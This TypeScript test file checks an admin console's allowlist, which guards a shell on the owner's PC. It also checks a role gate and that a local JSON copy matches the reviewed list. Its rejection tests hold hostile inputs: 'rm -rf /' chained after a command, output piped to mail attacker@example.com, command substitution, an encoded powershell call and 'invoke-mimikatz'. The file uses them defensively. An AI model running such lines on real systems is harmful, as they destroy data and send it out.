/**
 * Tests: the PC console's allowlist (2026-12-23).
 *
 * WHY. The console on /admin/pc is a box a person types into, and behind it is
 * a shell on the owner's PC. The allowlist is the only thing standing between
 * "type a line" and "run anything", so it is pinned here rather than trusted:
 *
 *   · every advertised line resolves to exactly one entry;
 *   · anything else is refused, with the list of what is allowed;
 *   · a line carrying shell syntax is refused, never cleaned;
 *   · the PC's own copy (scripts/local/pc-jobs.allowlist.json) matches this
 *     list field for field, so the machine cannot drift from the review;
 *   · only owner/admin/superadmin pass the role gate — a partner or viewer
 *     session, which the admin layout admits, does not.
 */
import { describe, it, expect } from 'vitest';
import * as fs from 'fs';
import * as path from 'path';
import {
  PC_JOBS,
  PC_JOB_MAX_LINE_LENGTH,
  PC_CONSOLE_ROLES,
  isPcConsoleRole,
  normalizeJobLine,
  resolveJobLine,
} from '../lib/server/pc-jobs';

const ROOT = path.resolve(__dirname, '..', '..', '..');
const PC_COPY = path.join(ROOT, 'scripts', 'local', 'pc-jobs.allowlist.json');

describe('pc-jobs: what the console accepts', () => {
  it('resolves every advertised line to its own entry', () => {
    for (const job of PC_JOBS) {
      const resolved = resolveJobLine(job.line);
      expect(resolved.ok, `line "${job.line}" did not resolve`).toBe(true);
      if (resolved.ok) expect(resolved.job.key).toBe(job.key);
    }
  });

  it('tolerates case and extra spaces, and nothing else', () => {
    expect(normalizeJobLine('  SYNC   Units  ')).toBe('sync units');
    const spaced = resolveJobLine('  Station   STOP ');
    expect(spaced.ok).toBe(true);
    if (spaced.ok) expect(spaced.job.key).toBe('station-stop');
  });

  it('refuses an unknown line and says what is allowed', () => {
    const refused = resolveJobLine('invoke-mimikatz');
    expect(refused.ok).toBe(false);
    if (!refused.ok) {
      expect(refused.error).toContain('not on the allowlist');
      expect(refused.allowed.length).toBe(PC_JOBS.length);
      expect(refused.allowed).toContain('diag disk');
    }
  });

  it('refuses shell syntax instead of cleaning it', () => {
    for (const line of [
      'sync units; rm -rf /',
      'sync units && whoami',
      'diag disk | mail attacker@example.com',
      'diag disk > C:\\Windows\\System32\\drivers\\etc\\hosts',
      '`calc.exe`',
      '$(calc.exe)',
      'powershell -enc SQBFAFgA',
    ]) {
      const refused = resolveJobLine(line);
      expect(refused.ok, `"${line}" was accepted`).toBe(false);
      if (!refused.ok) expect(refused.error).toMatch(/shell|not on the allowlist/i);
    }
  });

  it('refuses an empty line and an absurdly long one', () => {
    expect(resolveJobLine('   ').ok).toBe(false);
    expect(resolveJobLine('x'.repeat(PC_JOB_MAX_LINE_LENGTH + 1)).ok).toBe(false);
  });

  it('has unique keys and unique lines', () => {
    const keys = PC_JOBS.map((j) => j.key);
    const lines = PC_JOBS.map((j) => j.line);
    expect(new Set(keys).size).toBe(keys.length);
    expect(new Set(lines).size).toBe(lines.length);
  });

  it('runs only the three executables the PC knows how to start', () => {
    for (const job of PC_JOBS) {
      expect(['node', 'powershell', 'docker']).toContain(job.exe);
      expect(Array.isArray(job.args)).toBe(true);
      expect(job.timeoutMs).toBeGreaterThan(0);
      // A working directory that escapes the repo would let an entry run
      // somewhere the runner does not expect.
      if (job.cwd) expect(job.cwd.startsWith('..')).toBe(false);
    }
  });
});

describe('pc-jobs: the PC copy cannot drift from the reviewed list', () => {
  it('scripts/local/pc-jobs.allowlist.json matches lib/server/pc-jobs.ts', () => {
    const copy = JSON.parse(fs.readFileSync(PC_COPY, 'utf8')) as {
      jobs: Array<{
        key: string;
        line: string;
        aliases: string[];
        exe: string;
        args: string[];
        cwd: string;
        timeoutMs: number;
        readOnly: boolean;
      }>;
    };
    const fromTs = PC_JOBS.map((j) => ({
      key: j.key,
      line: j.line,
      aliases: j.aliases ?? [],
      exe: j.exe,
      args: j.args,
      cwd: j.cwd ?? '.',
      timeoutMs: j.timeoutMs,
      readOnly: j.readOnly,
    }));
    // Project the copy to the fields that decide what runs. The copy also
    // carries the label, which is documentation and may differ in wording.
    const fromCopy = copy.jobs.map((j) => ({
      key: j.key,
      line: j.line,
      aliases: j.aliases ?? [],
      exe: j.exe,
      args: j.args,
      cwd: j.cwd ?? '.',
      timeoutMs: j.timeoutMs,
      readOnly: j.readOnly,
    }));
    expect(fromCopy).toEqual(fromTs);
  });
});

describe('pc-jobs: who may open the console', () => {
  it('admits the owner and the admin roles', () => {
    for (const role of PC_CONSOLE_ROLES) expect(isPcConsoleRole(role)).toBe(true);
  });

  it('refuses every other portal role, including the ones the admin layout admits', () => {
    for (const role of [
      'partner',
      'viewer',
      'agent',
      'broker',
      'sales_agent',
      'manager',
      'operations_manager',
      'inventory_manager',
      'marketing_manager',
      'auditor',
      'customer',
      '',
      null,
      undefined,
      42,
    ]) {
      expect(isPcConsoleRole(role as unknown), `role ${String(role)} was admitted`).toBe(false);
    }
  });
});
